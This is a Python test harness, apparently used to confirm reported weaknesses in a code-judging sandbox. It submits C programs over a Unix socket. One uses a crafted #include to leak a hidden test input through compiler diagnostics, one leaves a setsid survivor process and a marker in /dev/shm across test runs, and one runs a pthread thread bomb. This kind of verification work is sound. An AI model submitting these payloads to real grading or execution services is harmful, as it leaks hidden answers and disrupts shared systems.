"""Empirical verification probes for Gemini B1/B2/B5 claims (2026-12-13).
Run as root on labcheck-server. Trusted harness; prints verdict evidence."""
import base64
import json
import socket
import time
from pathlib import Path

SOCK = "/run/labcheck-execd/execd.sock"
CH = Path("/home/labadmin/LabCheck/data/challenges")


def call(payload):
    with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as s:
        s.settimeout(120)
        s.connect(SOCK)
        s.sendall((json.dumps(payload) + "\n").encode())
        s.shutdown(socket.SHUT_WR)
        chunks = []
        while True:
            d = s.recv(65536)
            if not d:
                break
            chunks.append(d)
    return json.loads(b"".join(chunks).decode())


def run(source, **over):
    p = {"mode": "run", "challenge_id": "EXP01-Q01", "source_code": source,
         "stdin_text": "", "timeout_ms": 1000, "memory_mb": 256,
         "output_limit_bytes": 65536, "max_open_fds": 64, "artifacts": []}
    p.update(over)
    return call(p)


def evaluate(source, cid="EXP02-Q01", **over):
    p = {"mode": "evaluate", "challenge_id": cid, "source_code": source,
         "timeout_ms": 1000, "memory_mb": 256, "output_limit_bytes": 65536,
         "max_open_fds": 64, "artifacts": []}
    p.update(over)
    return call(p)


def b64d(s):
    return base64.b64decode(s or "").decode("utf-8", "replace")


# --- B1: compiler (root) reads hidden input via #include, leaks in diagnostics ---
secret = (CH / "experiment_02" / "Q01" / "tests" / "03.in").read_text().strip()
print(f"B1 secret 03.in = {secret!r}")
src = '#include "/job/inputs/03.in"\nint main(void){return 0;}\n'
resp = evaluate(src, "EXP02-Q01")
comp = (resp.get("stage1") or {}).get("compile", {})
diag = b64d(comp.get("diagnostics_b64", ""))
print(f"B1 compile_ok={comp.get('compiled_ok')} diag_contains_secret={secret in diag}")
print("B1 diag excerpt:", diag[:400].replace("\n", " | "))

# --- B5/B2: /dev/shm writable + setsid survivor across batch tests ---
SETSID_SRC = r"""
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/types.h>
#include <sys/stat.h>
int main(void){
  if(access("/dev/shm/marker_b2", F_OK)==0){ printf("SURVIVOR_MARKER_SEEN\n"); fflush(stdout); return 0; }
  FILE *f=fopen("/dev/shm/marker_b2","w"); if(!f){printf("SHM_WRITE_FAIL\n"); return 7;}
  fprintf(f,"x\n"); fclose(f);
  pid_t p=fork();
  if(p==0){ setsid(); sleep(3); unlink("/dev/shm/marker_b2"); _exit(0); }
  printf("MARKER_CREATED pid=%d\n", (int)p); fflush(stdout);
  return 0;
}
"""
resp = evaluate(SETSID_SRC, "EXP04-Q02")
outs = [b64d(e.get("stdout_b64", "")) for e in (resp.get("stage1") or {}).get("runs", [])]
seen = sum(1 for o in outs if "SURVIVOR_MARKER_SEEN" in o)
created = sum(1 for o in outs if "MARKER_CREATED" in o)
print(f"B2-setsid tests={len(outs)} created={created} survivor_seen_in={seen} first_out={outs[0].strip() if outs else None!r}")

# --- B2: thread bomb (pthread_create loop) ---
THREAD_SRC = r"""
#include <stdio.h>
#include <pthread.h>
#include <sys/types.h>
#include <unistd.h>
static void *spin(void *a){(void)a; for(;;){} return 0;}
int main(void){
  for(;;){ pthread_t t; int r=pthread_create(&t,0,spin,0); if(r!=0){printf("pthread_failed r=%d\n", r); fflush(stdout); return 4;} }
  return 0;
}
"""
t0 = time.monotonic()
resp = run(THREAD_SRC)
r = ((resp.get("run") or {}).get("run") or {})
print(f"B2-thread wall={time.monotonic()-t0:.1f}s ok={resp.get('ok')} err={resp.get('error')} "
      f"infra={r.get('infra_error')} timed_out={r.get('timed_out')} signal={r.get('term_signal')} "
      f"stdout={b64d(r.get('stdout_b64',''))[:120]!r}")

# --- health after probes ---
resp = run('#include <stdio.h>\nint main(void){printf("alive\\n");return 0;}\n')
r = ((resp.get("run") or {}).get("run") or {})
print(f"POST_PROBE alive_stdout={b64d(r.get('stdout_b64','')).strip()!r} infra={r.get('infra_error')}")
print("PROBE_DONE")
